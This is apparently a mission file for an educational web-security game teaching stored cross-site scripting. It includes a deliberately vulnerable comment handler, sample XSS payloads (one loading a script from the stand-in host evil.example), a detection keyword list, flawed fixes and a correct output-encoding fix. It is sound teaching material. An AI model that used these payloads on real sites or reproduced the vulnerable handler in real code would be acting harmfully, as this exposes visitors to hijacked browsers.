(function (FL) {
  "use strict";

  const post = (name, comment, ip = "198.51.100.44") => ({ ip, name, comment });

  FL.addMission({
    id: "the-comment-that-runs",
    title: "The comment that runs",
    weakness: "Cross-site scripting (XSS)",
    reference: { name: "CWE-79", url: "https://cwe.mitre.org/data/definitions/79.html" },
    summary: "Leave a comment that takes control of every reader's browser.",
    story: "A hobby forum lets anyone leave a comment. Whatever you write is shown to every visitor.",
    session: { name: "guest" },

    attack: {
      goal: "Post a comment that would run JavaScript in other visitors' browsers.",
      app: "Hobby forum: add a comment",
      fields: [{ name: "comment", label: "Your comment", multiline: true, value: "Nice photo!" }],
      button: "Post comment",
      hints: [
        "Try <b>hello</b> and look at \"Inside the server\". Your text becomes part of the page's HTML.",
        "HTML has a tag that holds JavaScript instead of text: <script>.",
        "Post this: <script>alert(1)</script>",
      ],
      solution: { comment: "<script>alert(1)</script>" },
      success: "Every visitor's browser would now run your code as if the forum had written it. A real attacker could act as those visitors. (Flipside only analyses the page. It never runs your script.)",
    },

    createServer: (server) => ({
      page(html) {
        server.trace("HTML sent to every visitor", html);
        const scripts = FL.html.findScripts(html);
        server.trace("Code a browser would run", scripts.length ? scripts.join("\n") : "none");
        return html;
      },
    }),
    vulnerable: function showComment(request, server) {
      const html = server.page(`<li>${request.name}: ${request.comment}</li>`);
      return { status: 200, html };
    },
    goalReached: (request, response) => FL.html.findScripts(response.html ?? "").length > 0,
    compromised: (request, response) => FL.html.findScripts(response.html ?? "").length > 0,
    works: (request, response) => FL.html.textOf(response.html ?? "") === `${request.name}: ${request.comment}`,
    isAttack: ({ response }) => FL.html.findScripts(response.html ?? "").length > 0,

    fields: {
      ip: "the network address the request came from",
      name: "who posted",
      comment: "what they wrote",
      status: "200 means the comment was posted",
    },
    log: (request, response) => ({
      ip: request.ip, name: request.name, comment: request.comment, status: response.status,
    }),
    normal: [
      { at: 20, request: post("ines", "I <3 this forum") },
      { at: 90, request: post("tom", "Is there a JavaScript course for beginners?", "198.51.100.47") },
      { at: 170, request: post("ines", "How do I make text bold? With <b> or <strong>?") },
      { at: 250, request: post("kofi", "My lens works best when 5 > f and f < 8", "198.51.100.49") },
      { at: 440, request: post("tom", "What does onload do? My script never starts.", "198.51.100.47") },
    ],
    rivals: [
      { at: 3600, request: post("x1", "<SCRIPT src=https://evil.example/a.js></SCRIPT>", "192.0.2.70") },
      { at: 3630, request: post("x1", "<img src=x onerror=alert(1)>", "192.0.2.70") },
      { at: 3655, request: post("x2", "<svg/onload=alert(1)>", "192.0.2.71") },
      { at: 3690, request: post("x2", "<a href=\"javascript:alert(1)\">free lenses</a>", "192.0.2.71") },
      { at: 3720, request: post("x3", "<img src=x onerror=alert(1)//", "192.0.2.72") },
    ],

    detect: {
      lesson: "Browsers have many ways to start a script, so attackers have many ways to write one. A rule for your own trick alone will miss the others.",
      hints: [
        "People write < in ordinary comments (I <3 this), and people ask about JavaScript. Neither is enough on its own.",
        "Code can also hide in attributes such as onerror= and onload=, and in links that start with javascript:. Test once, then read the missed lines.",
        "One condition: comment contains any of: <script, onerror=, onload=, javascript:. If your own attack used something else, add it.",
      ],
      solution: {
        match: "all",
        conditions: [{ field: "comment", op: "any_of", value: "<script, onerror=, onload=, javascript:" }],
        count: null,
      },
    },

    fixes: [
      {
        title: "Remove <script> tags from comments",
        handler: function showComment(request, server) {
          const cleaned = request.comment.replace(/<script.*?<\/script>/gis, "");
          const html = server.page(`<li>${request.name}: ${cleaned}</li>`);
          return { status: 200, html };
        },
        why: "The image trick has no script tag at all. There are dozens of ways to start a script, and you would have to remember every one, forever.",
      },
      {
        title: "Reject comments that mention scripts",
        handler: function showComment(request, server) {
          if (/script|onerror|onload/i.test(request.comment)) {
            return { status: 403, message: "That comment is not allowed." };
          }
          const html = server.page(`<li>${request.name}: ${request.comment}</li>`);
          return { status: 200, html };
        },
        why: "It stops these attackers until they use another event, such as onclick. Meanwhile, nobody can ask about a JavaScript course.",
      },
      {
        title: "Delete everything between < and >",
        handler: function showComment(request, server) {
          const cleaned = request.comment.replace(/<[^>]*>/g, "");
          const html = server.page(`<li>${request.name}: ${cleaned}</li>`);
          return { status: 200, html };
        },
        why: "One attacker simply left off the last >, and browsers are forgiving enough to accept that. Honest comments that mention <b> lose their words, too.",
      },
      {
        title: "Turn special characters into harmless text when showing them",
        right: true,
        handler: function showComment(request, server) {
          const escape = (text) => text
            .replaceAll("&", "&amp;")
            .replaceAll("<", "&lt;")
            .replaceAll(">", "&gt;")
            .replaceAll('"', "&quot;")
            .replaceAll("'", "&#39;");
          const html = server.page(`<li>${escape(request.name)}: ${escape(request.comment)}</li>`);
          return { status: 200, html };
        },
        why: "This is output encoding. &lt; tells the browser \"show a < sign here\", so it is never read as a tag. Nothing is deleted, and every comment appears exactly as written. Most modern web frameworks do this for you by default.",
      },
    ],

    takeaway: "Don't guess which input is evil. Encode everything for the place where you show it.",
    words: {
      "XSS": "Cross-site scripting: making someone else's website run your code in a visitor's browser.",
      "Output encoding": "Writing special characters so they are shown, not obeyed. Also called escaping.",
      "Payload": "The part of an attack that does the actual work, here the script.",
    },
  });
})((globalThis.Flipside ??= {}));
